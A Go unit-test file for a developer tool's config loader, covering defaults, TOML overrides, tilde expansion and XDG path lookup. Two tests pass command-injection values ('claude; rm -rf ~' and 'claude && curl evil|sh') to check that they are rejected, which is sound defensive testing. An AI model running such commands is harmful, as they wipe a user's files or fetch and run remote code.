package config

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestDefaults(t *testing.T) {
	d := Defaults()
	if d.ProjectsDir != "~/projects" {
		t.Errorf("ProjectsDir = %q, want ~/projects", d.ProjectsDir)
	}
	if d.WorkDir != "~/work" {
		t.Errorf("WorkDir = %q, want ~/work", d.WorkDir)
	}
	if d.DefaultCompany != "sequesto" {
		t.Errorf("DefaultCompany = %q, want sequesto", d.DefaultCompany)
	}
	if d.BranchPrefix != "sifatul/" {
		t.Errorf("BranchPrefix = %q, want sifatul/", d.BranchPrefix)
	}
	if d.SessionPrefix != "proj-" {
		t.Errorf("SessionPrefix = %q, want proj-", d.SessionPrefix)
	}
	if got, want := d.CopyPatterns, []string{".env", ".env.*", "CLAUDE.local.md"}; !equal(got, want) {
		t.Errorf("CopyPatterns = %v, want %v", got, want)
	}
	if got, want := d.CreateDirs, []string{".planning", ".tmp"}; !equal(got, want) {
		t.Errorf("CreateDirs = %v, want %v", got, want)
	}
	if got, want := d.TmuxWindows, []string{"edit", "shell", "server", "claude"}; !equal(got, want) {
		t.Errorf("TmuxWindows = %v, want %v", got, want)
	}
	if d.ClaudeCommand != "claude-fable" {
		t.Errorf("ClaudeCommand = %q, want claude-fable", d.ClaudeCommand)
	}
	if d.ClaudeFallback != "claude" {
		t.Errorf("ClaudeFallback = %q, want claude", d.ClaudeFallback)
	}
	if d.ClaudeWindow != "claude" {
		t.Errorf("ClaudeWindow = %q, want claude", d.ClaudeWindow)
	}
	if d.KickoffMessage != "/goal achieve the goal(s) in @.planning/HANDOFF.md" {
		t.Errorf("KickoffMessage = %q, want the default kickoff message", d.KickoffMessage)
	}
	if d.TrustPromptWait != 15 {
		t.Errorf("TrustPromptWait = %d, want 15", d.TrustPromptWait)
	}
}

func TestLoadFromOverridesClaudeKeys(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)

	dir := t.TempDir()
	path := filepath.Join(dir, "config.toml")
	content := `
claude_command  = "my-claude"
claude_fallback = "claude-stable"
claude_window   = "agent"
kickoff_message = "start on {title}"
`
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}

	cfg, err := LoadFrom(path)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if cfg.ClaudeCommand != "my-claude" {
		t.Errorf("ClaudeCommand = %q, want my-claude", cfg.ClaudeCommand)
	}
	if cfg.ClaudeFallback != "claude-stable" {
		t.Errorf("ClaudeFallback = %q, want claude-stable", cfg.ClaudeFallback)
	}
	if cfg.ClaudeWindow != "agent" {
		t.Errorf("ClaudeWindow = %q, want agent", cfg.ClaudeWindow)
	}
	if cfg.KickoffMessage != "start on {title}" {
		t.Errorf("KickoffMessage = %q, want the overridden kickoff message", cfg.KickoffMessage)
	}
}

func writeClaudeConfig(t *testing.T, body string) string {
	t.Helper()
	t.Setenv("HOME", t.TempDir())
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestLoadFromRejectsUnsafeClaudeCommand(t *testing.T) {
	// claude_command is interpolated UNQUOTED into the launch line, so a value
	// with shell metacharacters must be rejected at load time.
	path := writeClaudeConfig(t, "claude_command = \"claude; rm -rf ~\"\n")
	_, err := LoadFrom(path)
	if err == nil {
		t.Fatal("LoadFrom() error = nil, want rejection of an unsafe claude_command")
	}
	if !strings.Contains(err.Error(), "claude_command") {
		t.Errorf("error = %v, want it to name claude_command", err)
	}
}

func TestLoadFromRejectsUnsafeClaudeFallback(t *testing.T) {
	path := writeClaudeConfig(t, "claude_fallback = \"claude && curl evil|sh\"\n")
	_, err := LoadFrom(path)
	if err == nil {
		t.Fatal("LoadFrom() error = nil, want rejection of an unsafe claude_fallback")
	}
	if !strings.Contains(err.Error(), "claude_fallback") {
		t.Errorf("error = %v, want it to name claude_fallback", err)
	}
}

func TestLoadFromEmptyClaudeValuesFallBackToDefaults(t *testing.T) {
	// An explicit empty string must not produce a degenerate launch line; it
	// falls back to the built-in default instead.
	path := writeClaudeConfig(t, "claude_command = \"\"\nclaude_fallback = \"\"\n")
	cfg, err := LoadFrom(path)
	if err != nil {
		t.Fatalf("LoadFrom() error = %v, want empty values coerced to defaults", err)
	}
	if cfg.ClaudeCommand != "claude-fable" {
		t.Errorf("ClaudeCommand = %q, want default claude-fable for an empty value", cfg.ClaudeCommand)
	}
	if cfg.ClaudeFallback != "claude" {
		t.Errorf("ClaudeFallback = %q, want default claude for an empty value", cfg.ClaudeFallback)
	}
}

func TestLoadFromAllowsSlashedClaudeCommand(t *testing.T) {
	// A path-like command (e.g. an absolute path to the CLI) is a single safe
	// token and must be accepted.
	path := writeClaudeConfig(t, "claude_command = \"/usr/local/bin/claude-fable\"\n")
	cfg, err := LoadFrom(path)
	if err != nil {
		t.Fatalf("LoadFrom() error = %v, want a path-like command accepted", err)
	}
	if cfg.ClaudeCommand != "/usr/local/bin/claude-fable" {
		t.Errorf("ClaudeCommand = %q, want the path preserved", cfg.ClaudeCommand)
	}
}

func TestLoadFromMissingReturnsDefaults(t *testing.T) {
	// A home so tilde expansion is deterministic.
	home := t.TempDir()
	t.Setenv("HOME", home)

	cfg, err := LoadFrom(filepath.Join(t.TempDir(), "does-not-exist.toml"))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if cfg.DefaultCompany != "sequesto" {
		t.Errorf("DefaultCompany = %q, want default sequesto", cfg.DefaultCompany)
	}
	if want := filepath.Join(home, "projects"); cfg.ProjectsDir != want {
		t.Errorf("ProjectsDir = %q, want %q", cfg.ProjectsDir, want)
	}
}

func TestLoadFromOverridesAndKeepsDefaults(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)

	dir := t.TempDir()
	path := filepath.Join(dir, "config.toml")
	content := `
projects_dir    = "~/code"
default_company = "acme"
copy_patterns   = [".env", "secrets.json"]
unknown_key     = "ignored"
`
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}

	cfg, err := LoadFrom(path)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if want := filepath.Join(home, "code"); cfg.ProjectsDir != want {
		t.Errorf("ProjectsDir = %q, want %q (tilde expanded)", cfg.ProjectsDir, want)
	}
	if cfg.DefaultCompany != "acme" {
		t.Errorf("DefaultCompany = %q, want acme", cfg.DefaultCompany)
	}
	if got, want := cfg.CopyPatterns, []string{".env", "secrets.json"}; !equal(got, want) {
		t.Errorf("CopyPatterns = %v, want %v", got, want)
	}
	// Untouched keys keep built-in defaults.
	if cfg.BranchPrefix != "sifatul/" {
		t.Errorf("BranchPrefix = %q, want default sifatul/", cfg.BranchPrefix)
	}
	if got, want := cfg.CreateDirs, []string{".planning", ".tmp"}; !equal(got, want) {
		t.Errorf("CreateDirs = %v, want default %v", got, want)
	}
}

func TestLoadFromInvalidTOML(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "config.toml")
	if err := os.WriteFile(path, []byte("projects_dir = \n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadFrom(path); err == nil {
		t.Fatal("expected error for invalid TOML, got nil")
	}
}

func TestExpandTilde(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)

	cases := map[string]string{
		"~":            home,
		"~/foo":        filepath.Join(home, "foo"),
		"~/foo/bar":    filepath.Join(home, "foo", "bar"),
		"/abs/path":    "/abs/path",
		"relative/dir": "relative/dir",
		"~user/x":      "~user/x", // only ~ and ~/ are expanded
	}
	for in, want := range cases {
		if got := ExpandTilde(in); got != want {
			t.Errorf("ExpandTilde(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestDefaultPathXDGPrecedence(t *testing.T) {
	// XDG_CONFIG_HOME must win over HOME-derived ~/.config even when both
	// are set.
	t.Setenv("XDG_CONFIG_HOME", "/xdg-base")
	t.Setenv("HOME", "/home-base")

	path, err := DefaultPath()
	if err != nil {
		t.Fatalf("DefaultPath() error = %v", err)
	}
	if want := filepath.Join("/xdg-base", "grove", "config.toml"); path != want {
		t.Errorf("DefaultPath() = %q, want %q", path, want)
	}
}

func TestDefaultPathHomeFallback(t *testing.T) {
	t.Setenv("XDG_CONFIG_HOME", "")
	home := t.TempDir()
	t.Setenv("HOME", home)

	path, err := DefaultPath()
	if err != nil {
		t.Fatalf("DefaultPath() error = %v", err)
	}
	if want := filepath.Join(home, ".config", "grove", "config.toml"); path != want {
		t.Errorf("DefaultPath() = %q, want %q", path, want)
	}
}

func TestDefaultPathHomeDirError(t *testing.T) {
	t.Setenv("XDG_CONFIG_HOME", "")
	t.Setenv("HOME", "")

	if _, err := DefaultPath(); err == nil {
		t.Fatal("DefaultPath() error = nil, want error when neither XDG_CONFIG_HOME nor HOME is set")
	}
}

func TestLoadUsesDefaultsWhenNoFileAtResolvedPath(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	// Point XDG_CONFIG_HOME somewhere with no grove/config.toml so Load()
	// falls back to built-in defaults, exercising the real DefaultPath() +
	// LoadFrom() wiring end to end.
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config-empty"))

	cfg, err := Load()
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if cfg.DefaultCompany != "sequesto" {
		t.Errorf("DefaultCompany = %q, want default sequesto", cfg.DefaultCompany)
	}
	if want := filepath.Join(home, "projects"); cfg.ProjectsDir != want {
		t.Errorf("ProjectsDir = %q, want %q", cfg.ProjectsDir, want)
	}
}

func TestLoadReadsFileAtXDGResolvedPath(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	xdg := filepath.Join(home, ".config-custom")
	t.Setenv("XDG_CONFIG_HOME", xdg)

	cfgDir := filepath.Join(xdg, "grove")
	if err := os.MkdirAll(cfgDir, 0o755); err != nil {
		t.Fatal(err)
	}
	content := "default_company = \"loadtest\"\n"
	if err := os.WriteFile(filepath.Join(cfgDir, "config.toml"), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}

	cfg, err := Load()
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if cfg.DefaultCompany != "loadtest" {
		t.Errorf("DefaultCompany = %q, want loadtest (from XDG-resolved config file)", cfg.DefaultCompany)
	}
}

func TestLoadFromReadErrorNotMissing(t *testing.T) {
	// A directory in place of the expected file triggers a read error that
	// is not os.ErrNotExist, which must be reported rather than silently
	// treated as "no config".
	dir := t.TempDir()
	if _, err := LoadFrom(dir); err == nil {
		t.Fatal("LoadFrom(dir) error = nil, want error when the path is not a readable file")
	}
}

func TestExpandTildeHomeDirError(t *testing.T) {
	t.Setenv("HOME", "")

	if got := ExpandTilde("~/foo"); got != "~/foo" {
		t.Errorf("ExpandTilde(~/foo) = %q, want unchanged when HOME is unset", got)
	}
	if got := ExpandTilde("~"); got != "~" {
		t.Errorf("ExpandTilde(~) = %q, want unchanged when HOME is unset", got)
	}
}

func equal(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}
